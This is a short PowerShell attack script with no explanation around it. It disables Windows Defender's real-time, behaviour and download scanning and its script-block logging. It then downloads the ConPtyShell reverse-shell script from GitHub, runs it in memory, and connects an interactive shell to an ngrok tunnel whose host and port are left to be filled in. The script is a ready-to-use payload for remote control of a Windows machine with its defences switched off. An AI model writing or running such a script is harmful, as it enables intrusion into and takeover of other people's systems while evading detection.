$ngrokHost = "0.tcp.ngrok.io"   # FILL: from `ngrok tcp 4444` output
[int]$ngrokPort = 12345          # FILL: from ngrok output

Set-MpPreference -DisableRealtimeMonitoring $true `
                 -DisableIOAVProtection     $true `
                 -DisableScriptBlockLogging $true `
                 -DisableBehaviorMonitoring $true `
                 2>$null

IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing)
Invoke-ConPtyShell $ngrokHost $ngrokPort
